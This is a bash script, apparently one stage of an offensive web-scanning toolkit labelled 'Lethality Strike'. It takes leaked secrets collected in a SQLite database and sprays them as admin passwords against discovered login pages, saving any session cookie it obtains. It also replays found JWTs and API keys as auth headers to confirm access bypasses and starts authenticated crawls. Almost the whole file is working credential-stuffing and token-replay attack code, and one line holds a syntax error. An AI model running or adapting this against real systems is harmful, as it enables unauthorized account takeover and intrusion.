#!/usr/bin/env bash
# ═══════════════════════════════════════════════════════════════════════════════
#  §PHASE: LETHALITY STRIKE — The Final Post-Processor
# ═══════════════════════════════════════════════════════════════════════════════

TARGET="$1"
TARGET_DIR="$2"
DB_FILE="$3"

[[ -z "$TARGET" || -z "$TARGET_DIR" || -z "$DB_FILE" ]] && exit 1
[[ ! -f "$DB_FILE" ]] && exit 0

if ! command -v sqlite3 >/dev/null 2>&1; then
    echo "[!] sqlite3 not found, skipping Lethality Strike."
    exit 0
fi

RED='\033[0;31m'
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

echo ""
echo -e "\033[1;31m[☠] THE FINAL STRIKE: Executing Autonomous Lethality Post-Processor...\033[0m"

LETHALITY_REPORT="${TARGET_DIR}/vulnerabilities/LETHALITY_REPORT.md"
STRIKE_NOTES="${TARGET_DIR}/vulnerabilities/post_strike_notes.txt"

# ─── 1. Credential Recycler (Strike 1 Upgrade) ───
if [[ -n "${TARGET_DIR:-}" ]]; then
    echo -e "${BLUE}[INFO]${NC} Strike 1: Initiating Autonomous Credential Recycler..."
    EXPLOIT_DIR="${TARGET_DIR}/EXPLOITS"
    mkdir -p "$EXPLOIT_DIR" 2>/dev/null
    
    # Query for login/auth endpoints and unique leaked secrets
    login_urls=$(sqlite3 "$DB_FILE" "SELECT url FROM live_urls WHERE url LIKE '%login%' OR url LIKE '%signin%' OR url LIKE '%auth%' OR url LIKE '%admin%';" 2>/dev/null)
    secrets=$(sqlite3 "$DB_FILE" "SELECT DISTINCT leak FROM leaked_secrets;" 2>/dev/null)
    
    if [[ -n "$login_urls" && -n "$secrets" ]]; then
        while read -r login_path; do
            [[ -z "$login_path" ]] && continue
            while read -r secret; do
                [[ -z "$secret" ]] && continue
                
                # Extract potential password-like string if the leak is a line
                pass_val=$(echo "$secret" | grep -oE '[^ ]+$' | tr -d '"'\'' ')
                
                echo -e "${YELLOW}[TRY]${NC} Recycling credential on: $login_path"
                
                # Attempt POST request and monitor for session cookies or significant length changes
                res_tmp="/tmp/strike_res_$$.txt"
                curl -s -D - -X POST "$login_path" \
                    -d "username=admin&password=${pass_val}" \
                    -H "User-Agent: Mozilla/5.0" \
                    --connect-timeout 5 --max-time 10 \
                    -o "$res_tmp" 2>/dev/null
                
                if grep -qi "Set-Cookie:" "$res_tmp" 2>/dev/null; then
                    cookie=$(grep -i "Set-Cookie:" "$res_tmp" | awk '{print $2}' | head -1 | tr -d '\r\n')
                    if [[ -n "$cookie" ]]; then
                        echo -e "${GREEN}[SUCCESS]${NC} Active Session Discovered: $login_path"
                        echo "export GHOST_COOKIE='${cookie}'" > "${EXPLOIT_DIR}/active_session.env"
                        echo "export GHOST_HEADER='X-Authenticated-By: CrimsonWeb-Strike'" >> "${EXPLOIT_DIR}/active_session.env"
                        echo "- Successful Credential Recycle: admin:${pass_val} on ${login_path}" >> "$STRIKE_NOTES"
                        break 2 # Stop for this target once a session is found
                    fi
                fi
                rm -f "$res_tmp" 2>/dev/null
            done <<< "$secrets"
        done <<< "$login_urls"
    fi
fi

# ─── 2. JWT/Token Forger (Strike 2 Upgrade) ───
echo -e "${BLUE}[INFO]${NC} Strike 2: Initiating Autonomous Token Forger..."
error_urls="${TARGET_DIR}/tools_used/error_response_urls.txt"
bypass_out="${TARGET_DIR}/vulnerabilities/validated_auth_bypasses.txt"
mkdir -p "$(dirname "$bypass_out")" 2>/dev/null

if [[ -s "$error_urls" ]]; then
    # Extract JWTs or API-key looking strings from database
    potential_tokens=$(sqlite3 "$DB_FILE" "SELECT leak FROM leaked_secrets WHERE leak REGEXP 'eyJ[a-zA-Z0-9_-]{10,}' OR leak REGEXP '[a-zA-Z0-9_-]{32,}';" 2>/dev/null)
    
    if [[ -n "$potential_tokens" ]]; then
        while read -r token; do
            [[ -z "$token" ]] && continue
            raw_token=$(echo "$token" | grep -oE 'eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+|[a-zA-Z0-9_-]{32,}' | head -1)
            [[ -z "$raw_token" ]] && continue
            
            echo -e "${YELLOW}[TRY]${NC} Forging Auth on restricted endpoints with token: ${raw_token:0:15}..."
            
            # Use httpx to validate bypasses in bulk
            if command -v httpx >/dev/null 2>&1; then
                # Attempt Authorization: Bearer bypass
                httpx -l "$error_urls" -silent -mc 200 -H "Authorization: Bearer ${raw_token}" -o "/tmp/bypass_found_$$.txt" >/dev/null 2>&1
                if [[ -s "/tmp/bypass_found_$$.txt" ]]; then
                    while read -r b_url; do
                        echo -e "${GREEN}[BOOM]${NC} AUTH BYPASS CONFIRMED: $b_url"
                        echo "[STRIKE] Validated Token Bypass | URL: $b_url | Token: $raw_token" >> "$bypass_out"
                        echo "- Token Forgery Success: ${raw_token:0:20}... on ${b_url}" >> "$STRIKE_NOTES"
                    done < "/tmp/bypass_found_$$.txt"
                fi
                
                # Attempt X-API-Key bypass
                httpx -l "$error_urls" -silent -mc 200 -H "X-API-Key: ${raw_token}" -o "/tmp/bypass_found_x_$$.txt" >/dev/null 2>&1
                if [[ -s "/tmp/bypass_found_x_$$.txt" ]]; then
                    while read -r b_url; do
                        echo -e "${GREEN}[BOOM]${NC} X-API-KEY BYPASS CONFIRMED: $b_url"
                        echo "[STRIKE] Validated API Key Bypass | URL: $b_url | Key: $raw_token" >> "$bypass_out"
                        echo "- API Key Forgery Success: ${raw_token...} on ${b_url}" >> "$STRIKE_NOTES"
                    done < "/tmp/bypass_found_x_$$.txt"
                fi
                rm -f "/tmp/bypass_found_$$.txt" "/tmp/bypass_found_x_$$.txt" 2>/dev/null
            fi
        done <<< "$potential_tokens"
    fi
fi

# ─── 3. Legacy Catch-all (Preserving original logic) ───
if command -v katana >/dev/null 2>&1; then
    echo -e "${BLUE}[INFO]${NC} Strike 3: Checking for Authenticated Bypass Crawl targets..."
    bypassed_urls=$(sqlite3 "$DB_FILE" "SELECT bypass FROM validated_bypasses;" 2>/dev/null)
    
    if [[ -n "$bypassed_urls" ]]; then
        while read -r bypass; do
            [[ -z "$bypass" ]] && continue
            echo -e "${BLUE}[INFO]${NC} Launching deep katana crawl on validated bypass: $bypass"
            katana -u "$bypass" ${GHOST_HEADER_FLAGS:-} -d 4 -jc -o "/tmp/katana_strike_$$.txt" >/dev/null 2>&1 &
            sleep 0.5
            echo "- Triggered authenticated katana crawl on $bypass" >> "$STRIKE_NOTES"
        done <<< "$bypassed_urls"
    fi
fi

# ─── 4. Report Finalization ───
if [[ -f "$STRIKE_NOTES" ]]; then
    echo "" >> "$LETHALITY_REPORT"
    echo "## ⚡ Autonomous Lethality Strike Results" >> "$LETHALITY_REPORT"
    cat "$STRIKE_NOTES" >> "$LETHALITY_REPORT"
    rm -f "$STRIKE_NOTES" 2>/dev/null || true
    
    echo -e "${GREEN}[✓] Lethality Strike triggers executed and appended to LETHALITY_REPORT.md.${NC}"
else
    echo -e "${GREEN}[✓] Lethality Strike Complete. No strike triggers activated.${NC}"
fi
